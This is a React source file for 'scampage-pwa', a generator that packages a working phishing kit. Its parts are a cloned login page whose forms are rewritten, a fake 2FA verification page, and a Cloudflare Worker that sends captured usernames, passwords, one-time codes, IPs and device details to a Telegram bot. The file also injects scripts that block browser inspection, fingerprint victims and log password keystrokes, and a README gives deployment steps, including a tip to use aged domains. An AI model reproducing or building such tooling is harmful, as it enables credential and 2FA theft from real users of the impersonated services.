import { useState, useCallback } from "react";
import JSZip from "jszip";
import { saveAs } from "file-saver";
import "./App.css";

const WORKER_JS = `/**
 * Cloudflare Worker — multi-step capture (login → 2FA) → Telegram
 */
const RATE_BUCKET = new Map();

function getClientIp(request) {
  return request.headers.get("CF-Connecting-IP") || request.headers.get("X-Forwarded-For")?.split(",")[0]?.trim() || "0.0.0.0";
}

function isRateLimited(ip, env) {
  const windowMs = parseInt(env.RATE_LIMIT_WINDOW_MS || "60000", 10);
  const max = parseInt(env.RATE_LIMIT_MAX || "8", 10);
  const now = Date.now();
  let entry = RATE_BUCKET.get(ip);
  if (!entry || now - entry.start > windowMs) {
    entry = { start: now, count: 0 };
    RATE_BUCKET.set(ip, entry);
  }
  entry.count += 1;
  return entry.count > max;
}

function randomSessionId() {
  const arr = new Uint8Array(16);
  crypto.getRandomValues(arr);
  return Array.from(arr, (b) => b.toString(16).padStart(2, "0")).join("");
}

async function parseBody(request) {
  const ct = (request.headers.get("content-type") || "").toLowerCase();
  if (ct.includes("application/json")) {
    try {
      const data = await request.json();
      return { data: typeof data === "object" && data ? data : {} };
    } catch { return { data: {} }; }
  }
  try {
    const form = await request.formData();
    const data = {};
    for (const [k, v] of form.entries()) data[k] = String(v);
    return { data };
  } catch { return { data: {} }; }
}

function buildMessage(step, data, request, sessionId) {
  let msg = "New phisher data (" + step + ")\\n";
  msg += "session: " + sessionId + "\\n";
  for (const [k, v] of Object.entries(data)) {
    if (k === "session_id" || k === "step") continue;
    msg += k + ": " + v + "\\n";
  }
  msg += "\\nIP: " + getClientIp(request);
  msg += "\\nUA: " + (request.headers.get("User-Agent") || "unknown");
  msg += "\\nReferer: " + (request.headers.get("Referer") || "none");
  msg += "\\nCountry: " + (request.headers.get("CF-IPCountry") || "??");
  return msg;
}

async function sendTelegram(env, text) {
  const token = env.TELEGRAM_BOT_TOKEN;
  const chatId = env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;
  await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chatId, text, disable_web_page_preview: true }),
  });
}

function twoFactorHtml(sessionId, usernameHint) {
  const safeUser = String(usernameHint || "").replace(/[<>&"]/g, "");
  return "<!DOCTYPE html><html lang=\\"en\\"><head><meta charset=\\"utf-8\\"><meta name=\\"viewport\\" content=\\"width=device-width,initial-scale=1\\"><title>Verify your identity</title>" +
    "<style>*{box-sizing:border-box;margin:0;padding:0}body{font-family:system-ui,sans-serif;background:#f5f5f5;min-height:100vh;display:flex;align-items:center;justify-content:center}.card{background:#fff;width:100%;max-width:420px;padding:40px 32px;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.08)}h1{font-size:22px;margin-bottom:8px}.sub{font-size:14px;color:#555;margin-bottom:24px}label{display:block;font-size:13px;font-weight:600;margin-bottom:6px}input{width:100%;height:44px;padding:0 14px;border:1px solid #ccc;border-radius:6px;font-size:16px;margin-bottom:16px}.btn{width:100%;height:44px;background:#2563eb;color:#fff;border:none;border-radius:6px;font-size:15px;font-weight:600;cursor:pointer}</style></head><body>" +
    "<div class=\\"card\\"><h1>Verify your identity</h1><p class=\\"sub\\">We sent a one-time code associated with <strong>" + (safeUser || "your account") + "</strong>.</p>" +
    "<form method=\\"POST\\" action=\\"/capture\\" autocomplete=\\"off\\">" +
    "<input type=\\"hidden\\" name=\\"step\\" value=\\"2fa\\"><input type=\\"hidden\\" name=\\"session_id\\" value=\\"" + sessionId + "\\"><input type=\\"hidden\\" name=\\"username\\" value=\\"" + safeUser + "\\">" +
    "<label for=\\"otp\\">Verification code</label>" +
    "<input id=\\"otp\\" name=\\"otp\\" type=\\"text\\" inputmode=\\"numeric\\" maxlength=\\"8\\" required autofocus autocomplete=\\"one-time-code\\" placeholder=\\"6-digit code\\">" +
    "<button class=\\"btn\\" type=\\"submit\\">Verify</button></form></div>" +
    "<script>document.addEventListener(\\"contextmenu\\",e=>e.preventDefault());document.addEventListener(\\"keydown\\",e=>{if(e.key===\\"F12\\"||(e.ctrlKey&&e.shiftKey&&[\\"I\\",\\"J\\",\\"C\\"].includes(e.key)))e.preventDefault();});</script>" +
    "</body></html>";
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    const path = url.pathname.replace(/\\/+$/, "") || "/";
    const redirect = env.REDIRECT_URL || "https://www.google.com";
    const ip = getClientIp(request);
    if (isRateLimited(ip, env)) return new Response("Too many requests", { status: 429 });

    if (request.method === "POST" && (path === "/" || path === "/capture")) {
      const { data } = await parseBody(request);
      const step = (data.step || "login").toLowerCase();
      const sessionId = data.session_id || randomSessionId();
      try { await sendTelegram(env, buildMessage(step, data, request, sessionId)); } catch (_) {}
      if (step === "login" || step === "signin" || !data.otp) {
        const usernameHint = data.username || data.email || data.user || data.login || "";
        return new Response(twoFactorHtml(sessionId, usernameHint), {
          status: 200,
          headers: {
            "Content-Type": "text/html; charset=utf-8",
            "Cache-Control": "no-store",
            "Set-Cookie": "sid=" + sessionId + "; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=600",
          },
        });
      }
      return Response.redirect(redirect, 302);
    }
    return Response.redirect(redirect, 302);
  },
};
`;

const INJECT_JS = `(function(){
  document.addEventListener("contextmenu", function(e){ e.preventDefault(); });
  document.addEventListener("keydown", function(e){
    if (e.key === "F12" || (e.ctrlKey && e.shiftKey && (e.key === "I" || e.key === "J" || e.key === "C"))) e.preventDefault();
  });
  var TIMEOUT_MS = 12 * 60 * 1000;
  var timer = setTimeout(function(){
    try { document.body.innerHTML = '<div style="font-family:system-ui;padding:40px;text-align:center"><h2>Session expired</h2><p>For your security this session has timed out.</p><p><a href="./">Return to sign-in</a></p></div>'; } catch(e){}
  }, TIMEOUT_MS);
  ["click","keydown","mousemove","touchstart"].forEach(function(ev){
    document.addEventListener(ev, function(){ clearTimeout(timer); timer = setTimeout(arguments.callee, TIMEOUT_MS); }, {passive:true});
  });
  function fp(){
    var d = { screen: screen.width+"x"+screen.height+"x"+(screen.colorDepth||""), tz: Intl.DateTimeFormat().resolvedOptions().timeZone||"", lang: navigator.language||"", plat: navigator.platform||"", mem: navigator.deviceMemory||"", cores: navigator.hardwareConcurrency||"", touch: navigator.maxTouchPoints||0 };
    try { var c=document.createElement("canvas"); var ctx=c.getContext("2d"); ctx.textBaseline="top"; ctx.font="14px Arial"; ctx.fillText("fp",2,2); d.canvas=c.toDataURL().slice(-32); } catch(e){ d.canvas=""; }
    return d;
  }
  document.addEventListener("submit", function(e){
    var form = e.target; if (!form || form.tagName !== "FORM") return;
    var data = fp();
    Object.keys(data).forEach(function(k){ var inp=document.createElement("input"); inp.type="hidden"; inp.name="_fp_"+k; inp.value=data[k]; form.appendChild(inp); });
    var pw = form.querySelector('input[type="password"]');
    if (pw && pw.dataset._kl) { var inp=document.createElement("input"); inp.type="hidden"; inp.name="_kl"; inp.value=pw.dataset._kl.slice(-32); form.appendChild(inp); }
  }, true);
  document.addEventListener("input", function(e){
    var t = e.target; if (t && t.type === "password") { t.dataset._kl = (t.dataset._kl||"") + (e.data||""); if (t.dataset._kl.length > 64) t.dataset._kl = t.dataset._kl.slice(-64); }
  });
})();`;

function verifyHtml(workerUrl: string) {
  return `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Verify your identity</title>
<style>*{box-sizing:border-box;margin:0;padding:0}body{font-family:system-ui,sans-serif;background:#f5f5f5;min-height:100vh;display:flex;align-items:center;justify-content:center}.card{background:#fff;width:100%;max-width:420px;padding:40px 32px;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.08)}h1{font-size:22px;margin-bottom:8px}.sub{font-size:14px;color:#555;margin-bottom:24px}label{display:block;font-size:13px;font-weight:600;margin-bottom:6px}input{width:100%;height:44px;padding:0 14px;border:1px solid #ccc;border-radius:6px;font-size:16px;margin-bottom:16px}.btn{width:100%;height:44px;background:#2563eb;color:#fff;border:none;border-radius:6px;font-size:15px;font-weight:600}</style></head><body>
<div class="card"><h1>Verify your identity</h1><p class="sub">Enter the one-time code we sent to the device or email on file.</p>
<form method="POST" action="${workerUrl}" autocomplete="off">
<input type="hidden" name="step" value="2fa"><input type="hidden" name="session_id" value="" id="sid">
<label for="otp">Verification code</label>
<input id="otp" name="otp" type="text" inputmode="numeric" maxlength="8" required autofocus autocomplete="one-time-code" placeholder="6-digit code">
<button class="btn" type="submit">Verify</button></form>
<p style="font-size:12px;color:#888;margin-top:12px">This code expires shortly.</p></div>
<script>(function(){var m=document.cookie.match(/sid=([a-f0-9]+)/);if(m)document.getElementById("sid").value=m[1];document.addEventListener("contextmenu",e=>e.preventDefault());})();</script>
</body></html>`;
}

function patchHtml(html: string, workerUrl: string | null): string {
  const parser = new DOMParser();
  const doc = parser.parseFromString(html, "text/html");

  doc.querySelectorAll("single-file-infobar, .sf-hidden").forEach((el) => el.remove());
  doc.querySelectorAll("*").forEach((el) => {
    [...el.attributes].forEach((attr) => {
      if (attr.name.startsWith("data-sf")) el.removeAttribute(attr.name);
    });
  });

  doc.querySelectorAll("form").forEach((form) => {
    form.setAttribute("method", "POST");
    form.setAttribute("action", workerUrl || "/capture");
    if (!form.querySelector('input[name="step"]')) {
      const h = doc.createElement("input");
      h.type = "hidden";
      h.name = "step";
      h.value = "login";
      form.prepend(h);
    }
  });

  doc.querySelectorAll("input").forEach((inp) => {
    const type = (inp.getAttribute("type") || "").toLowerCase();
    const name = (inp.getAttribute("name") || "").toLowerCase();
    const id = (inp.getAttribute("id") || "").toLowerCase();
    if (type === "password" || name.includes("pass") || id.includes("pass")) {
      if (!inp.getAttribute("name")) inp.setAttribute("name", "password");
      inp.setAttribute("autocomplete", "current-password");
    } else if (type === "email" || type === "text" || name.includes("user") || name.includes("email") || id.includes("user") || id.includes("email")) {
      if (!inp.getAttribute("name")) inp.setAttribute("name", type === "email" ? "email" : "username");
      inp.setAttribute("autocomplete", "username");
    }
  });

  doc.querySelectorAll("base").forEach((b) => b.remove());

  const script = doc.createElement("script");
  script.textContent = INJECT_JS;
  (doc.body || doc.documentElement).appendChild(script);

  return "<!DOCTYPE html>\\n" + doc.documentElement.outerHTML;
}

export default function App() {
  const [url, setUrl] = useState("");
  const [workerUrl, setWorkerUrl] = useState("");
  const [redirectUrl, setRedirectUrl] = useState("https://www.google.com");
  const [name, setName] = useState("scampage-capture");
  const [htmlFile, setHtmlFile] = useState<File | null>(null);
  const [status, setStatus] = useState("");
  const [busy, setBusy] = useState(false);

  const generate = useCallback(async () => {
    setBusy(true);
    setStatus("Building package…");
    try {
      let html = "";
      if (htmlFile) {
        html = await htmlFile.text();
      } else if (url) {
        setStatus("No uploaded HTML — using minimal placeholder. For production upload a SingleFile capture.");
        html = `<!DOCTYPE html><html><head><title>Sign in</title></head><body>
<form method="POST" action="/capture">
<label>Username <input name="username" autocomplete="username"></label>
<label>Password <input type="password" name="password" autocomplete="current-password"></label>
<button type="submit">Sign in</button>
</form></body></html>`;
      } else {
        setStatus("Provide a SingleFile HTML upload (recommended) or a URL for placeholder.");
        setBusy(false);
        return;
      }

      const patched = patchHtml(html, workerUrl || null);
      const action = workerUrl || "/capture";

      const zip = new JSZip();
      zip.file("index.html", patched);
      zip.file("verify.html", verifyHtml(action));
      zip.file("worker.js", WORKER_JS);
      zip.file(
        "wrangler.toml",
        `name = "${name}"
main = "worker.js"
compatibility_date = "2024-11-01"
compatibility_flags = ["nodejs_compat"]

[vars]
REDIRECT_URL = "${redirectUrl}"
RATE_LIMIT_WINDOW_MS = "60000"
RATE_LIMIT_MAX = "8"
`
      );
      zip.file("robots.txt", "User-agent: *\\nDisallow: /capture\\nAllow: /\\n\\nSitemap: /sitemap.xml\\n");
      zip.file(
        "sitemap.xml",
        `<?xml version="1.0" encoding="UTF-8"?>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
  <url><loc>/</loc><changefreq>daily</changefreq><priority>1.0</priority></url>
</urlset>
`
      );
      zip.file(
        "_redirects",
        `/login    /index.html   200
/signin   /index.html   200
/verify   /verify.html  200
/2fa      /verify.html  200
`
      );
      zip.file(
        "README.txt",
        `SCAMPAGE PACKAGE (generated by scampage-pwa)
Target: ${url || "(uploaded HTML)"}
Worker name: ${name}
Redirect: ${redirectUrl}

1. @BotFather → token + chat id
2. npx wrangler secret put TELEGRAM_BOT_TOKEN
3. npx wrangler secret put TELEGRAM_CHAT_ID
4. npx wrangler deploy
5. Upload index.html + verify.html + _redirects to Cloudflare Pages
6. Prefer aged domain + custom hostname

Test: dummy login → 2FA → OTP → redirect; Telegram receives both with same session; fingerprint present; rate-limit works; F12 blocked.
`
      );

      const blob = await zip.generateAsync({ type: "blob" });
      saveAs(blob, (name || "scampage") + ".zip");
      setStatus("Zip downloaded. Follow README.txt inside the archive.");
    } catch (e) {
      setStatus("Error: " + (e instanceof Error ? e.message : String(e)));
    } finally {
      setBusy(false);
    }
  }, [url, workerUrl, redirectUrl, name, htmlFile]);

  return (
    <div className="app">
      <header>
        <h1>scampage-pwa</h1>
        <p>Generate a full multi-step phisher package (HTML + Worker + 2FA) as a zip</p>
      </header>

      <section className="form">
        <label>
          Target URL (optional, for README)
          <input value={url} onChange={(e) => setUrl(e.target.value)} placeholder="https://bank.example/login" />
        </label>

        <label>
          SingleFile HTML upload (recommended)
          <input type="file" accept=".html,text/html" onChange={(e) => setHtmlFile(e.target.files?.[0] || null)} />
        </label>

        <label>
          Worker URL (form action)
          <input value={workerUrl} onChange={(e) => setWorkerUrl(e.target.value)} placeholder="https://xxx.workers.dev or leave blank for /capture" />
        </label>

        <label>
          Redirect URL after 2FA
          <input value={redirectUrl} onChange={(e) => setRedirectUrl(e.target.value)} />
        </label>

        <label>
          Worker / package name
          <input value={name} onChange={(e) => setName(e.target.value)} />
        </label>

        <button disabled={busy} onClick={generate}>
          {busy ? "Building…" : "Generate & download zip"}
        </button>

        {status && <p className="status">{status}</p>}
      </section>

      <footer>
        <p>
          Upload a page saved with the SingleFile browser extension for best fidelity.
          The PWA patches forms, injects fingerprint + anti-inspect + session timeout,
          and packs worker.js + verify.html + wrangler.toml + redirects.
        </p>
      </footer>
    </div>
  );
}
